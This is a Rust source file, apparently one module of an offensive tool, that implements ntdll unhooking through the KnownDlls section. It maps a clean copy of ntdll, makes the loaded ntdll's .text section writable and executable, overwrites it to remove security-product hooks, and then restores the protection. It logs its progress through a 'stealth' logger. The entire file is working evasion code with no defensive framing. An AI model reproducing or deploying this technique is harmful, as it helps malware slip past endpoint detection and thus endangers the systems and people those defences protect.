#![allow(dead_code)]

use std::ptr::null_mut;

use ntapi::ntmmapi::{NtMapViewOfSection, NtProtectVirtualMemory, NtUnmapViewOfSection};
use ntapi::ntobapi::NtClose;
use winapi::ctypes::c_void;
use winapi::shared::ntdef::{
    InitializeObjectAttributes, NT_SUCCESS, OBJ_CASE_INSENSITIVE, OBJECT_ATTRIBUTES, UNICODE_STRING,
};
use winapi::um::winnt::{PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, SECTION_MAP_READ, SECTION_QUERY};
use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

use crate::logger::{log_debug, log_ok, log_stealth, log_warn};

const NTDLL_KNOWN_DLL: &str = "\\KnownDlls\\ntdll.dll";

type NtOpenSectionFn =
    unsafe extern "system" fn(*mut *mut c_void, u32, *mut OBJECT_ATTRIBUTES) -> i32;

unsafe fn get_nt_open_section() -> Option<NtOpenSectionFn> {
    let h = GetModuleHandleA(PCSTR(b"ntdll.dll\0".as_ptr())).ok()?;
    let addr = GetProcAddress(h, PCSTR(b"NtOpenSection\0".as_ptr()))?;
    Some(std::mem::transmute(addr))
}

fn rtl_init_unicode_string(us: *mut UNICODE_STRING, buf: *const u16) {
    unsafe {
        if buf.is_null() {
            (*us).Buffer = null_mut();
            (*us).Length = 0;
            (*us).MaximumLength = 0;
            return;
        }
        let mut len = 0usize;
        let mut p = buf;
        while *p != 0 {
            len += 1;
            p = p.add(1);
        }
        len *= 2;
        if len > 0xfffc {
            len = 0xfffc;
        }
        (*us).Buffer = buf as *mut u16;
        (*us).Length = len as u16;
        (*us).MaximumLength = (len + 2) as u16;
    }
}

unsafe fn get_text_bounds(ntdll_base: *mut u8) -> Option<(usize, usize)> {
    let dos = ntdll_base as *const winapi::um::winnt::IMAGE_DOS_HEADER;
    if (*dos).e_magic != 0x5A4D {
        return None;
    }
    let nt_off = (*dos).e_lfanew as usize;
    let nt = ntdll_base.add(nt_off) as *const winapi::um::winnt::IMAGE_NT_HEADERS64;
    if (*nt).Signature != 0x0000_4550 {
        return None;
    }

    let file_hdr = &(*nt).FileHeader;
    let sec_off = nt_off
        + 4
        + std::mem::size_of::<winapi::um::winnt::IMAGE_FILE_HEADER>()
        + file_hdr.SizeOfOptionalHeader as usize;

    let num_sections = file_hdr.NumberOfSections as usize;
    for i in 0..num_sections {
        let sec = ntdll_base.add(
            sec_off + i * std::mem::size_of::<winapi::um::winnt::IMAGE_SECTION_HEADER>(),
        ) as *const winapi::um::winnt::IMAGE_SECTION_HEADER;
        let name = &(*sec).Name;
        if name[0] == b'.'
            && name[1] == b't'
            && name[2] == b'e'
            && name[3] == b'x'
            && name[4] == b't'
        {
            let va = (*sec).VirtualAddress as usize;
            let vsize = *(*sec).Misc.VirtualSize() as usize;
            return Some((va, vsize));
        }
    }
    None
}

pub fn unhook_ntdll() -> bool {
    unsafe {
        log_stealth("Ntdll unhooking via KnownDlls");

        let nt_open_section = match get_nt_open_section() {
            Some(f) => f,
            None => {
                log_warn("NtOpenSection not found in ntdll");
                return false;
            }
        };

        let mut wide: Vec<u16> = NTDLL_KNOWN_DLL.encode_utf16().collect();
        wide.push(0);

        let mut us: UNICODE_STRING = std::mem::zeroed();
        rtl_init_unicode_string(&mut us, wide.as_ptr());

        let mut attr: OBJECT_ATTRIBUTES = std::mem::zeroed();
        InitializeObjectAttributes(
            &mut attr,
            &mut us,
            OBJ_CASE_INSENSITIVE,
            null_mut(),
            null_mut(),
        );

        let mut h_section: *mut c_void = null_mut();
        let status = nt_open_section(
            &mut h_section,
            SECTION_MAP_READ | SECTION_QUERY,
            &mut attr,
        );

        if !NT_SUCCESS(status) {
            log_warn(&format!("NtOpenSection(KnownDlls) failed: {:#X}", status));
            return false;
        }

        let mut base_addr: *mut c_void = null_mut();
        let mut view_size: usize = 0;

        let status = NtMapViewOfSection(
            h_section,
            -1isize as *mut c_void,
            &mut base_addr,
            0,
            0,
            null_mut(),
            &mut view_size,
            1,
            0,
            PAGE_EXECUTE_READ,
        );

        let _ = NtClose(h_section);

        if !NT_SUCCESS(status) {
            log_warn(&format!("NtMapViewOfSection failed: {:#X}", status));
            return false;
        }

        let clean_base = base_addr as *mut u8;
        log_debug(&format!("KnownDlls ntdll mapped at {:?}", clean_base));

        let current_base = GetModuleHandleA(PCSTR(b"ntdll.dll\0".as_ptr()))
            .map(|h| h.0 as *mut u8)
            .unwrap_or(null_mut());

        if current_base.is_null() {
            log_warn("GetModuleHandleA(ntdll.dll) returned null");
            let _ = NtUnmapViewOfSection(-1isize as *mut c_void, base_addr);
            return false;
        }

        let (text_rva, text_size) = match get_text_bounds(clean_base) {
            Some(v) => v,
            None => {
                log_warn("Could not locate .text section in KnownDlls ntdll");
                let _ = NtUnmapViewOfSection(-1isize as *mut c_void, base_addr);
                return false;
            }
        };

        let src = clean_base.add(text_rva);
        let dst = current_base.add(text_rva);

        let mut old_protect: u32 = 0;
        let mut region_size = text_size;
        let mut region_base = dst as *mut c_void;

        let status = NtProtectVirtualMemory(
            -1isize as *mut c_void,
            &mut region_base,
            &mut region_size,
            PAGE_EXECUTE_READWRITE,
            &mut old_protect,
        );

        if !NT_SUCCESS(status) {
            log_warn(&format!("NtProtectVirtualMemory(RWX) failed: {:#X}", status));
            let _ = NtUnmapViewOfSection(-1isize as *mut c_void, base_addr);
            return false;
        }

        std::ptr::copy_nonoverlapping(src, dst, text_size);

        let mut old_protect2: u32 = 0;
        let mut region_size2 = text_size;
        let mut region_base2 = dst as *mut c_void;
        let status = NtProtectVirtualMemory(
            -1isize as *mut c_void,
            &mut region_base2,
            &mut region_size2,
            PAGE_EXECUTE_READ,
            &mut old_protect2,
        );

        if !NT_SUCCESS(status) {
            log_warn(&format!(
                "NtProtectVirtualMemory(RX restore) failed: {:#X}",
                status
            ));
        }

        let _ = NtUnmapViewOfSection(-1isize as *mut c_void, base_addr);

        log_ok(&format!(
            "ntdll .text restored: {} bytes at {:#X}",
            text_size, dst as usize
        ));
        true
    }
}